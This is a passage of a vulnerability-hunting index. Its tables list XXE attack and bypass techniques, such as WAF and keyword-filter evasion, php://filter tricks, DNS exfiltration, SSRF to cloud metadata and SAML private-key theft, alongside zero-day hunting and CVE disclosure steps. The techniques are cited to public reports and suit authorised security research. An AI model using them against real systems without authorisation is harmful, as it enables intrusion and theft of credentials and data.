| LFI→source→dormant XXE-as-SSRF | LFI discloses parse path; XXE hits internal | hunt-xxe.md → Disclosed Report Citations | H1 #415233 |
| RSS/Atom feed ingestion XXE | pulse/feed body DOCTYPE file read | hunt-xxe.md → Disclosed Report Citations | H1 #505947 |
| SVG profile-picture upload XXE→SSRF | thumbnailer; IMDS entity | hunt-xxe.md → Disclosed Report Citations | H1 #897244 |
| PowerPoint .pptx import blind XXE | slide1.xml external DTD chain | hunt-xxe.md → Disclosed Report Citations | H1 #334488 |
| Adobe Commerce CosmicSting XXE→RCE | Laminas simplexml_load_string nested body | hunt-xxe.md → Disclosed Report Citations | CVE-2024-34102 H1 #2871792 |
| PHP impossible XXE four-obstacle bypass | double loadXML + NONET + DOCTYPE nodeType check | hunt-xxe.md → Step-by-Step Hunting Methodology | - |
| DOCTYPE SYSTEM survival past flag-less loadXML | xmlParseDocTypeDecl parses SYSTEM attr | hunt-xxe.md → Bypass Techniques | - |
| PE resolution before post-parse DOCTYPE check | %name; expands during loadXML | hunt-xxe.md → Bypass Techniques | - |
| php://filter/resource= NONET bypass | LIBXML_NONET only checks http:// prefix | hunt-xxe.md → Bypass Techniques | - |
| internal-PE injection without LIBXML_NOENT | xmlExpandPEsInEntityValue expands internal PEs | hunt-xxe.md → Bypass Techniques | - |
| wrapwrap + lightyear dechunk file read | valid PE value; XML_MAX_NAME_LENGTH 50KB | hunt-xxe.md → Payload & Detection Patterns | - |
| data: protocol + zlib + DNS exfil | outbound TCP blocked | hunt-xxe.md → Bypass Techniques | - |
| error-based double-base64 entity-name leak | display_errors on; = in entity name | hunt-xxe.md → Bypass Techniques | - |
| Java multi-line OOB SMB/UNC via netdoc:// | JDK FTP/HTTP \n-block; anonymous SMB | hunt-xxe.md → Bypass Techniques | - |
| JDK fingerprint via FTP OOB logs | no FTP request = Windows or missing file | hunt-xxe.md → Bypass Techniques | - |
| SimpleSAMLphp IdP auth bypass via XXE | read config + private key; sign Assertion | hunt-xxe.md → Real Impact Examples | CVE-2024-52596 |
| Keyword blacklist case/encoding bypass | ENTITY/DOCTYPE/SYSTEM filtered | hunt-xxe.md → Bypass Techniques | - |
| Alternative URI scheme bypass | php://filter, netdoc, jar, gopher | hunt-xxe.md → Bypass Techniques | - |
| Comment-encased XML declaration WAF bypass | <!--?xml version="2.0" ?--> | hunt-xxe.md → Bypass Techniques | - |
| PUBLIC doctype instead of SYSTEM | PeopleSoft/SAML parsers | hunt-xxe.md → Bypass Techniques | - |
| Content-Type mismatch / omit to sniff | application/json; charset=xml etc. | hunt-xxe.md → Bypass Techniques | - |

## Zero-day

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Parser differential (CDN+origin / XML lib + business logic / URL parser + allowlist) | two parsers process same input; vendor tested each in isolation | hunt-zeroday.md → Common Root Causes | - |
| Encoding / normalization confusion (NFKC/NFD, overlong UTF-8, mixed-width, double-encoding) | app re-encodes or normalizes attacker-controlled values | hunt-zeroday.md → Common Root Causes | - |
| Feature interaction (fetch-URL + redirect-follow + allowlist; upload + processor; OAuth link + email change) | two features compose in an undocumented way | hunt-zeroday.md → Common Root Causes | - |
| State-machine race (replay-after-consume, interleaved flows, TOCTOU check-then-write) | tokens validated at issuance not use; auth/session/SAML/OAuth surfaces | hunt-zeroday.md → Common Root Causes | - |
| Untrusted input into second-stage processor (image/video/PDF/archive/feed/headless) | upload/import/preview/render/convert/fetch endpoints | hunt-zeroday.md → Common Root Causes | - |
| Trust-boundary assumption (internal endpoints, X-Forwarded-*, Origin trusted) | low-privilege caller reaches internal API or trusted-header path | hunt-zeroday.md → Common Root Causes | - |
| Resource accounting gap (unbounded input → cost-scaling op) | hashing/regex/parser/DB write with no length/count cap | hunt-zeroday.md → Common Root Causes | - |
| Novelty gate before deep validation | any hypothesis; NVD/cve.org/GitHub/vendor search | hunt-zeroday.md → Step-by-Step Hunting Methodology | - |
| Structurally-valid-but-weird probe (duplicate JSON keys, type swaps, negative indices) | black-box; malformed input trips scanners | hunt-zeroday.md → Bypass Techniques | - |
| Encoding-seam differential probe | WAF/edge normalizes differently than origin | hunt-zeroday.md → Bypass Techniques | - |
| Origin-past-WAF for true component reach | hypothesis must test origin, not edge wrapper | hunt-zeroday.md → Bypass Techniques | - |
| Multi-path retest when blocked by edge | alternate hostname / HTTP/2 vs 1.1 / alternate verb / chunked | hunt-zeroday.md → Bypass Techniques | - |
| security.txt / SECURITY.md / GitHub PVR contact discovery | disclosure-channel enumeration | hunt-zeroday.md → Step-by-Step Hunting Methodology | - |
| CNA ladder (supplier CNA → GitHub Advisory → CISA CVD → MITRE CNA-LR) | CVE-REGISTRATION-ONLY or Mode A Step 9 | hunt-zeroday.md → Step-by-Step Hunting Methodology | - |
| CVE Record Format 5.1.0 assembly (cvssV4_0 + cvssV3_1, lessThan ranges) | CVE prep; product + version range + CWE + description + reference | hunt-zeroday.md → Step-by-Step Hunting Methodology | - |
| Dual CVSS 3.1 + 4.0 scoring (4.0 AT/VC-VI-VA/SC-SI-SA) | impact assessment; ~21% severity band shift | hunt-zeroday.md → Step-by-Step Hunting Methodology | - |
| Gate 0 four-question validation | before any report or disclosure pipeline | hunt-zeroday.md → Gate 0 Validation | - |
| Independent validation subagent (re-run repro + re-run dedup) | before log_finding / disclosure | hunt-zeroday.md → Validation Subagent | - |
| Submission-manifest approval gate | external action (CVE request / vendor submit / publish) | hunt-zeroday.md → Step-by-Step Hunting Methodology | - |
